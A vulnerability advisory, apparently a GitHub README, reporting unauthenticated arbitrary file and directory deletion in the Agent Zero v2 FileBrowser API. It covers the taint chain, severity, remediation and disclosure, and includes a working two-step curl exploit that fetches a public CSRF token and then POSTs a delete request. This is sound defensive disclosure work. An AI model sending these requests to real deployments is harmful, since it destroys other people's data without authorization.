# Agent Zero FileBrowser API — Unauthenticated Arbitrary File Deletion Vulnerability Audit & Reproduction

[![CVE](https://img.shields.io/badge/CVE-PENDING-lightgrey)](https://github.com/taalsa/Agent-Zero-unauthorized-arbitrary-file-deletion)
[![CVSS](https://img.shields.io/badge/CVSS_3.1-9.1_Critical-red)](https://www.first.org/cvss/specification-document)
[![CWE-306](https://img.shields.io/badge/CWE-306-red)](https://cwe.mitre.org/data/definitions/306.html)
[![CWE-73](https://img.shields.io/badge/CWE-73-red)](https://cwe.mitre.org/data/definitions/73.html)
[![Status](https://img.shields.io/badge/status-draft-yellow)](https://github.com/taalsa/Agent-Zero-unauthorized-arbitrary-file-deletion)

> **Vulnerability:** The FileBrowser endpoint `POST /api/delete_work_dir_file` of Agent Zero v2 requires no login or session authentication — in the default deployment (no login password configured) the `requires_auth` decorator passes every request (helpers/api.py:175-187), and the CSRF token is obtainable from the public `GET /api/csrf_token` endpoint with only an `Origin` header. `FileBrowser.base_dir` is the drive root `C:\` (helpers/file_browser.py:86-88), and the only path check is `is_relative_to(drive root)`, which is true for every absolute path on the drive. `delete_file` then removes files with `os.remove()` (:180) and directory trees recursively with `shutil.rmtree()` (:182).
>
> **Impact:** With zero credentials and zero user interaction, a single HTTP request deletes any file or directory tree on the entire drive, including locations outside the agent work directory — destruction of user data and application state, highest reachability when the service is bound to `0.0.0.0`.

**Internal tracking ID:** `AZ-2026-004`

## Metadata

| Field | Value |
|---|---|
| Affected product | Agent Zero v2 (Web API, default deployment without login password) |
| Vulnerable component | `api/delete_work_dir_file.py:10` (`DeleteWorkDirFile.process`) → `helpers/file_browser.py:174` (`delete_file`) → `:180` (sink-1 `os.remove`) / `:182` (sink-2 `shutil.rmtree`) |
| Vulnerability type | CWE-306 Missing Authentication for Critical Function (related CWE-73 External Control of File Name or Path) |
| Taint source | HTTP request body `path` parameter (drive-relative absolute path) |
| Trigger condition | Fetch CSRF token via public `GET /api/csrf_token` (Origin header only), then POST directly; no login, no user interaction |
| CVSS 3.1 | **9.1 Critical** — `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` |
| Verified effect | Unauthenticated recursive deletion of a real out-of-workdir directory tree (logs / db / config, 3 real content files) succeeded via `shutil.rmtree`; during the campaign window a real file `MTF105.tmp` was also deleted |

## Summary

Agent Zero v2 ships a built-in FileBrowser Web API for managing the agent work directory. Its delete endpoint accepts a caller-supplied `path` and is protected by a CSRF token only — the token comes from a public endpoint, and the authentication layer is a no-op in the default deployment. The path validation is equally ineffective: `base_dir` is the drive root and the only check is `is_relative_to(base_dir)`, which passes for every absolute path on that drive. As a result:

- No login, no session, no credentials are required.
- The `path` parameter addresses any file or directory on the system drive.
- Files are deleted with `os.remove()`; directories with recursive `shutil.rmtree()`.
- The API returns the refreshed file list, confirming the deletion to the attacker.

Anyone who can reach the Web API can wipe arbitrary files and directory trees on the host — user data, application state, or system files. The same missing authentication affects the sibling rename / move / create-folder / edit / download endpoints, which share the same `FileBrowser` instance and the same auth stub.

## Vulnerability Location & Taint Chain

| Step | Function · Line | Description |
|---|---|---|
| Auth layer | `helpers/api.py:175-187` (`requires_auth` decorator) | No login password configured → every request passes (default deployment) |
| CSRF layer | `api/csrf_token.py:17` (`GetCsrfToken`, public GET) | Token endpoint requires no login; Origin allows localhost / 127.0.0.1 by default; non-browser clients can forge the `Origin` header |
| API entry | `DeleteWorkDirFile.process` (`api/delete_work_dir_file.py:10`) | Prepends `/` to the path and calls straight through |
| Path check | `FileBrowser._entry_path` (`file_browser.py:162-172`) | `base_dir = C:\` (`:86`); `is_relative_to(C:\)` is always true for full-drive paths |
| Sink-1 | `file_browser.py:180` `os.remove(full_path)` | File / symlink deletion |
| Sink-2 | `file_browser.py:182` `shutil.rmtree(full_path)` | Recursive directory deletion |
| Echo | Refreshed file list returned | Attacker can confirm the deletion result |

**Taint chain:** HTTP body `path` → `process` → `delete_file` → `_entry_path` (check is effectively a no-op) → `os.remove` / `rmtree` (`file_browser.py:180/182`). The API path is a drive-relative absolute path (e.g. `/agent-zero/agent-zero-main/usr/workdir/x` maps to `C:/agent-zero/agent-zero-main/usr/workdir/x`). There is **no** effective "path must be within the agent workdir" check anywhere in the chain.

## Why This Is a Generic Defect (G1–G5)

| # | Argument | Evidence |
|---|---|---|
| G1 | **Vulnerable by default** | Default deployment has no login password → `requires_auth` passes; CSRF token is publicly obtainable |
| G2 | **Multiple taint paths share one root** | delete / rename / move / create-folder / edit / download all share the same `FileBrowser` and the same auth stub |
| G3 | **Decoupled from execution layer** | Pure HTTP triggers it; the model is never involved (standalone exp reproduces deterministically in seconds) |
| G4 | **Cross-deployment** | `run_ui` / docker share the same Flask route table (`register_api_route`, `helpers/api.py:206`) |
| G5 | **Filtering is not a security boundary** | `is_relative_to(C:\)` equals no validation; `safe_filename` only guards the filename segment, not the path; `base_dir` being the drive root is a design flaw (admitted in source comments) |

## Reproduction

### Prerequisites

Local Agent Zero v2 running (`cd C:\agent-zero\agent-zero-main && python run_ui.py`, wait for "Agent Zero is running"). This vulnerability needs **no LLM** and reproduces deterministically in seconds.

### Run the exploit

The repository includes `exp_v4_delete.py` — a real-payload reproduction (it builds a simulated user-data directory tree next to `A0_HOME`, deletes it through the unauthorized API, and cleans up afterwards).

```bash
python exp_v4_delete.py
```

Expected output (excerpt):

```
删除前: 目录树存在 = True
<<< HTTP 200 | {"data": ...}
删除后: 目录树存在 = False  残留文件数 = 0
[V4] 结果: VULNERABLE -- 未授权递归删除 workdir 外真实目录树 (rmtree 生效)
```

Environment variables:

| Variable | Default | Meaning |
|---|---|---|
| `TARGET` | `http://127.0.0.1:5000` | Agent Zero service base URL |
| `A0_HOME` | `C:\agent-zero\agent-zero-main` | Agent Zero source root (target tree is created next to it, outside the workdir) |
| `EXP_HTTP_TIMEOUT` | `20` | HTTP request timeout (seconds) |

### Real-payload target

1. `MTF4_DATA/` — a real multi-file directory tree created next to `A0_HOME` (outside the workdir): `logs/app.log` + `db/data.db` + `config.ini`, then deleted as a whole via the unauthorized API (`shutil.rmtree` recursive path).

### Manual curl reproduction

```bash
TOKEN=$(curl -s http://127.0.0.1:5000/api/csrf_token -H "Origin: http://127.0.0.1:5000" | jq -r .token)
curl -s -X POST http://127.0.0.1:5000/api/delete_work_dir_file \
  -H "Origin: http://127.0.0.1:5000" -H "X-CSRF-Token: $TOKEN" -H "Content-Type: application/json" \
  -d '{"path": "/agent-zero/agent-zero-main/usr/workdir/MTF_EXP_DEL.tmp", "currentPath": "/"}'
```

Note: the API `path` is a drive-relative absolute path (`FileBrowser.base_dir=C:\`); a bare short path resolves to the drive root. Do **not** point it at real sensitive files — the exp script performs automatic cleanup.

## Real-target verification (authentic payload)

Real-payload verification — unauthenticated recursive deletion of an out-of-workdir real directory tree (3 files including subdirectory) fully succeeded, 0 files remaining (**VULNERABLE**, `shutil.rmtree` recursive path confirmed). During the campaign window a strict two-stage pass also deleted the real file `MTF105.tmp` (see `log/source_reach.jsonl`).

## Remediation

**P0 — Add authentication and shrink the fence (primary fix).**
Disable all file-mutation APIs in unauthenticated deployments (or force a login password), and change `FileBrowser.base_dir` from the drive root to the agent work directory (`usr/workdir`) so that the `is_relative_to` check is actually meaningful.

**P1 — Harden the CSRF token endpoint.**
Add rate limiting to `/api/csrf_token` and enforce a strict Origin allow-list (only the real page origin), preventing non-browser clients from forging the `Origin` header to obtain tokens.

**P2 — Defence in depth.**
Audit-log deletion operations and introduce a recycle-bin mechanism instead of calling `os.remove` directly; keep the Web UI bound to `127.0.0.1` by default.

**Workaround for operators today.**
Set a login password for Agent Zero (`AUTH_LOGIN_PASSWORD` and related auth settings), keep the Web UI bound to `127.0.0.1` or behind an authenticated reverse proxy, and avoid exposing the service to untrusted networks.

## Evidence

| # | Item | Status |
|---|---|---|
| 1 | Sink source code: `delete_file` uses `os.remove` / `rmtree`; `base_dir` is the drive root `C:/` (`file_browser.py`) | Verified |
| 2 | `exp_v4_delete.py` execution: build a real out-of-workdir directory tree + POST `delete_work_dir_file` | Verified |
| 3 | Measured output: HTTP 200, disk verification — the directory tree is gone | Verified |
| 4 | Before/after disk state comparison: `Get-ChildItem` can no longer find the path | Verified |

Screenshots referenced in the audit report are stored under `screenshots/`.

## Disclosure

All testing was performed on self-owned services on a local network. No third-party system and no real credential was involved. The exploit builds its own simulated target tree and cleans up automatically; it never points at real sensitive files.

| Date | Event |
|---|---|
| 2026-11 | Code audit; unauthenticated arbitrary file deletion reproduced against local Agent Zero v2 |
| 2026-11 | Advisory drafted at this repository |

**Reporter:** [taalsa](https://github.com/taalsa)

## References

- Agent Zero repository — https://github.com/agent0ai/agent-zero
- Delete endpoint (`process`) — https://github.com/agent0ai/agent-zero/blob/main/api/delete_work_dir_file.py
- `file_browser.py` (sinks) — https://github.com/agent0ai/agent-zero/blob/main/helpers/file_browser.py
- `api.py` (missing authentication) — https://github.com/agent0ai/agent-zero/blob/main/helpers/api.py
- CWE-306 — https://cwe.mitre.org/data/definitions/306.html
- CWE-73 — https://cwe.mitre.org/data/definitions/73.html
- CVSS v3.1 — https://www.first.org/cvss/specification-document

## License

This repository contains vulnerability research and reproduction material for Agent Zero's FileBrowser API unauthenticated arbitrary file deletion. It is intended for defensive security, auditing, and educational use only.
